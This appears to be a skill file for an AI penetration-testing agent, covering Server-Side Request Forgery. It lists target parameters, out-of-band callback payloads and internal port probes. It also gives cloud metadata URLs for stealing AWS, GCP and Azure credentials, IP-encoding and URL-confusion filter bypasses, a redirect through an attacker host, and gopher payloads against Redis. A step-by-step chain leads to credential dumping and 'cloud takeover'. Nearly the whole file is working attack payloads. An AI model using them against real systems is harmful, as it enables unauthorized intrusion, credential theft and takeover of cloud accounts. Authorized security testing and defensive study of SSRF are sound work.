---
name: web-ssrf
description: Server-Side Request Forgery — internal network access, cloud IMDS, blind SSRF with OOB confirmation, protocol escalation, filter bypass. Load when a parameter fetches a URL or remote resource.
---
# SKILL: web-ssrf
SCOPE: Server-Side Request Forgery — internal network access, cloud IMDS, blind SSRF
       with OOB confirmation, protocol escalation, filter bypass.
Load when a URL/URL-like parameter is processed server-side.

---
## DETECTION

  Target parameters to test:
    url=, callback=, webhook=, src=, href=, path=, dest=, redirect=,
    load=, fetch=, proxy=, request=, target=, feed=, api=, resource=

  OOB confirmation (REQUIRED for blind):
    param=http://oob.{{COLLAB}}/
    param=https://oob.{{COLLAB}}/
    # HTTP callback = SSRF confirmed. Then escalate.

  Error-based detection (no OOB):
    param=http://127.0.0.1/     → connection refused vs timeout = port difference
    param=http://169.254.169.254/ → IMDS response = cloud SSRF

---
## INTERNAL NETWORK SCANNING

  # Enumerate internal subnets via SSRF:
  param=http://192.168.1.{{1-254}}/   (use Burp Intruder)
  param=http://10.0.0.{{1-254}}:8080/

  # Common internal services to probe:
  http://127.0.0.1:22/         # SSH banner
  http://127.0.0.1:3306/       # MySQL
  http://127.0.0.1:6379/       # Redis
  http://127.0.0.1:8080/       # Admin panel
  http://127.0.0.1:9200/       # Elasticsearch
  http://127.0.0.1:2375/       # Docker API (unauth)
  http://127.0.0.1:10250/      # Kubelet
  http://127.0.0.1:4243/       # Docker daemon

---
## CLOUD IMDS (HIGH SEVERITY)

  # AWS IMDSv1:
  http://169.254.169.254/latest/meta-data/
  http://169.254.169.254/latest/meta-data/iam/security-credentials/
  http://169.254.169.254/latest/user-data

  # GCP:
  http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
  # (requires Metadata-Flavor: Google header — try both with and without)

  # Azure:
  http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/
  http://169.254.169.254/metadata/instance?api-version=2021-02-01

  # ECS / Fargate:
  http://169.254.170.2${AWS_CONTAINER_CREDENTIALS_RELATIVE_URI}

---
## FILTER BYPASS

  IP encoding variants:
    http://2130706433/          (127.0.0.1 as decimal)
    http://0x7f000001/          (hex)
    http://0177.0.0.1/          (octal)
    http://127.1/               (short form)
    http://[::1]/               (IPv6 loopback)
    http://[::]/ → http://[::ffff:127.0.0.1]/

  URL structure confusion:
    http://allowed.com@169.254.169.254/
    http://169.254.169.254#allowed.com
    http://allowed.com.169.254.169.254.nip.io/  (DNS wildcard resolution)

  Redirect chain:
    param=https://attacker.com/redirect → attacker's server returns 302 to IMDS
    # Causes server-side follow → bypasses URL allowlists that only check first URL

  Protocol escalation:
    file:///etc/passwd
    gopher://127.0.0.1:6379/_*1%0d%0a$4%0d%0aPING%0d%0a   (Redis via gopher)
    dict://127.0.0.1:11211/stat                              (Memcached)

---
## BLIND SSRF — OOB CHAIN

  1. Confirm HTTP callback at OOB server
  2. Pivot to internal IP scan (timing-based: fast=open, slow=closed/filtered)
  3. Probe IMDS (any cloud indicators from earlier recon?)
  4. Protocol escalation (gopher → Redis/Memcached if detected)
  5. Full internal request (dump IMDS credentials → cloud takeover)

---
## IMPACT ESCALATION

  Blind SSRF (OOB only):           Low–Medium
  Internal port scan confirmed:     Medium
  IMDS credentials obtained:        Critical (cloud takeover)
  Redis/Memcached via gopher:       High (data access / RCE)
  Docker API (2375) accessible:     Critical (container escape)

---
## ROUTING
  IMDS creds obtained  → cloud-k8s/SKILL.md
  Internal RCE paths   → post-exploitation/SKILL.md
  Filter blocking      → bypass-evasion/SKILL.md (§ SSRF BYPASS)
  Finding confirmed    → finding-qualification/SKILL.md
